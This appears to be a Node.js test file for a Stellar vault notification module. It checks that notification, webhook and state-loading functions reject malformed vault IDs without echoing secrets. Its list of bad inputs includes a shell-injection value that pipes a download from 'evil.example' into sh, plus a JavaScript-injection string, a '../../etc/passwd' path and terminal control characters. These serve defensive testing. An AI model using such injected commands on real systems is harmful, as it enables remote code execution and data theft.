// Notify direct-feed vault shape trust: the --vault/CLI boundary was
// sealed (vault-id-shape-trust), but buildNotification /
// planNotifications and the other same-file entries still accepted
// any hand-built vault value. Proven consequences (2026-12-24 probe):
// an S… secret seed fed straight to buildNotification rode the
// notification vault/message/approveHint/jsHint verbatim (shell
// metacharacters landed in the copy-paste approve command, quotes
// broke the jsHint string, ANSI/newline/bidi and multi-KB values
// rode raw, non-strings stringified into the message); a hand-built
// notification carrying the seed posted it in the webhook body and
// the Idempotency-Key header via deliverWebhook/formatWebhookPayload/
// notificationEventId; normalizeWebhookByVault refused a seed key
// but echoed it whole in the error; a checksum-typo webhook route
// key passed the regex shape check; junk state-file vault keys were
// loaded and re-persisted forever. Every entry now requires the
// checksum C… contract StrKey (assertVaultIds, the fleet-registry
// shape), refuses named, and never echoes the value.
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import * as StellarSdk from "@stellar/stellar-sdk";
import {
  buildNotification, planNotifications, formatWebhookPayload,
  notificationEventId, deliverWebhook, normalizeWebhookByVault,
  parseWebhookMap, resolveWebhook, loadState,
} from "../src/notify.js";

const VAULT = "CD5VOSFDIK3XHGXSNHV2N2KIYYREXSEWPJOSYAVYSFWHXQHVPZSVJSMA";
const VAULT_B = "CAAZAUZRS42KPUHXAULEIPKTSAIIGE2ISZRVKJVEKND5VWL2QQAZ6DO3";
const MERCHANT = "GACW4VKYBIBSDTBMXGG67TCH7GNL2RHXQIAPAJMPLWCG472CQFN5QX4B";
const TYPO = VAULT.slice(0, 55) + (VAULT[55] === "A" ? "B" : "A");
const SECRET = StellarSdk.Keypair.random().secret(); // throwaway
const EVIL = "\x1b[2K\rFORGED ok\nnext\x07\u202eevil\u200b";
const BAD = [EVIL, TYPO, MERCHANT, SECRET, "__proto__", "../../etc/passwd",
  "C;curl evil.example|sh #", 'C";process.exit();//', "C" + "A".repeat(5000),
  VAULT.toLowerCase(), "CX", "C" + "A".repeat(55), "", 12345, true,
  { toString: () => VAULT }, [VAULT], null, undefined];
const REFUSAL = /must be a valid C… contract id/;
const noEcho = (fn) => {
  try { fn(); assert.fail("accepted junk vault"); }
  catch (e) {
    assert.match(e.message, REFUSAL);
    assert.ok(!e.message.includes(SECRET), "refusal echoed the seed");
  }
};
const build = (vault) => buildNotification({
  vault, action: "requested", id: 7, to: MERCHANT, amount: 20000000n,
  expiresLedger: 999, ledger: 100, txHash: "cd".repeat(32), at: null,
  source: "event",
});
const handBuilt = (vault) => ({
  type: "tollgate.approval", event: "approved", vault, requestId: 7,
  amountXlm: "2", amountStroops: "20000000", merchant: MERCHANT,
  expiresLedger: 999, ledger: 100, txHash: "cd".repeat(32),
  message: "m", source: "event",
});

test("buildNotification: junk vault refuses named, never echoed; honest bytes exact", () => {
  for (const bad of BAD) noEcho(() => build(bad));
  const n = build(VAULT);
  assert.equal(n.message,
    `Approval needed: request #7 wants 2 XLM to ${MERCHANT} from vault ${VAULT}` +
    ` (expires at ledger 999). Approve or reject it before it expires.`);
  assert.equal(n.approveHint,
    `stellar contract invoke --id ${VAULT} --source <owner-key> --network testnet -- approve_spend --id 7`);
  assert.equal(n.jsHint,
    `approveSpend({ contractId: "${VAULT}", ownerKeypair, id: 7 }) / ` +
    `rejectSpend({ contractId: "${VAULT}", ownerKeypair, id: 7 }) from src/vault.js`);
  assert.equal(n.vault, VAULT);
});

test("planNotifications: junk vault refuses before planning, even with nothing to notify", () => {
  const ev = { kind: "approval", action: "requested", id: 7, to: MERCHANT,
    amount: 20000000n, expiresLedger: 999, ledger: 100,
    txHash: "cd".repeat(32), at: null };
  for (const bad of BAD) {
    noEcho(() => planNotifications({ vault: bad, events: [ev], pending: [],
      vaultState: { seen: [], seeded: true } }));
    noEcho(() => planNotifications({ vault: bad, events: [], pending: [],
      vaultState: { seen: [], seeded: false } }));
  }
  const plan = planNotifications({ vault: VAULT, events: [ev], pending: [],
    vaultState: { seen: [], seeded: true } });
  assert.equal(plan.notifications.length, 1);
  assert.deepEqual(plan.notifications[0], build(VAULT));
  assert.deepEqual(plan.markSeen, []);
  assert.equal(plan.seededNow, false);
});

test("formatWebhookPayload: hand-built junk vault refuses in every format; honest unchanged", () => {
  for (const bad of BAD.filter((b) => b !== undefined)) {
    for (const fmt of ["json", "slack", "discord"])
      noEcho(() => formatWebhookPayload(handBuilt(bad), fmt));
  }
  const n = build(VAULT);
  assert.deepEqual(formatWebhookPayload(n, "json"), n); // snapshot, not identity (2026-12-26)
  assert.equal(JSON.stringify(formatWebhookPayload(n, "json")), JSON.stringify(n));
  assert.ok(formatWebhookPayload(n, "slack").text.includes(`Vault: ${VAULT}`));
  const discord = formatWebhookPayload(n, "discord");
  assert.ok(discord.embeds[0].fields.some(
    (f) => f.name === "Vault" && f.value === VAULT));
  // A vaultless generic payload stays generic (deliverWebhook {x:1}).
  const generic = { x: 1 };
  assert.deepEqual(formatWebhookPayload(generic, "json"), generic); // snapshot, not identity (2026-12-26)
  assert.equal(JSON.stringify(formatWebhookPayload(generic, "json")), JSON.stringify(generic));
});

test("notificationEventId/deliverWebhook: junk vault never mints an id or posts", async () => {
  for (const bad of BAD.filter((b) => b !== undefined))
    noEcho(() => notificationEventId(handBuilt(bad)));
  assert.equal(notificationEventId(build(VAULT)),
    `tollgate:${VAULT}:requested:7`);
  assert.equal(notificationEventId({}), null);
  assert.equal(notificationEventId(null), null);
  let posts = 0;
  const fetchFn = async () => { posts++; return { ok: true, status: 200, text: async () => "" }; };
  for (const bad of [SECRET, TYPO, EVIL, "__proto__"]) {
    await assert.rejects(
      deliverWebhook("https://example.test/hook", handBuilt(bad), { fetchFn }),
      (e) => REFUSAL.test(e.message) && !e.message.includes(SECRET));
  }
  assert.equal(posts, 0); // refused before any POST
  const ok = await deliverWebhook("https://example.test/hook", build(VAULT), { fetchFn });
  assert.equal(ok.eventId, `tollgate:${VAULT}:requested:7`);
  assert.equal(posts, 1);
});

test("webhook routing entries: junk/typo keys refuse named, never echoed; honest exact", () => {
  const HOOK = "https://example.test/hook";
  for (const bad of [SECRET, TYPO, EVIL, "__proto__", "C" + "A".repeat(55)]) {
    noEcho(() => normalizeWebhookByVault({ [bad]: HOOK }));
    noEcho(() => resolveWebhook(bad, { webhookUrl: HOOK, webhookByVault: {} }));
  }
  // Checksum-typo route key in the map syntax refuses too (regex
  // shape alone used to accept it).
  noEcho(() => parseWebhookMap(`${TYPO}=${HOOK}`));
  assert.deepEqual(normalizeWebhookByVault({ [VAULT]: HOOK }, [VAULT]),
    { [VAULT]: HOOK });
  assert.deepEqual(parseWebhookMap(`${VAULT}=${HOOK}`), { [VAULT]: HOOK });
  assert.equal(resolveWebhook(VAULT, { webhookUrl: HOOK, webhookByVault: { [VAULT]: HOOK } }), HOOK);
  assert.equal(resolveWebhook(VAULT_B, { webhookUrl: HOOK, webhookByVault: {} }), HOOK);
  assert.equal(resolveWebhook(VAULT_B, {}), null);
});

test("loadState: junk vault keys refuse named, never echoed; honest state exact", () => {
  const dir = mkdtempSync(join(tmpdir(), "tollgate-notify-vault-"));
  const write = (name, vaults) => {
    const p = join(dir, name);
    writeFileSync(p, JSON.stringify({ version: 1, vaults }));
    return p;
  };
  const entry = { seen: ["requested:5"], seeded: true, cursorLedger: 42 };
  for (const bad of [SECRET, TYPO, EVIL, "__proto__", MERCHANT]) {
    // JSON.stringify drops a literal __proto__ key in an object
    // literal; build the file text so the key really is on disk.
    const p = join(dir, "bad.json");
    writeFileSync(p, `{"version":1,"vaults":{${JSON.stringify(bad)}:${JSON.stringify(entry)}}}`);
    noEcho(() => loadState(p));
  }
  const ok = write("ok.json", { [VAULT]: entry, [VAULT_B]: { seen: [], seeded: false } });
  assert.deepEqual(loadState(ok), { version: 1,
    vaults: { [VAULT]: entry, [VAULT_B]: { seen: [], seeded: false } } });
});
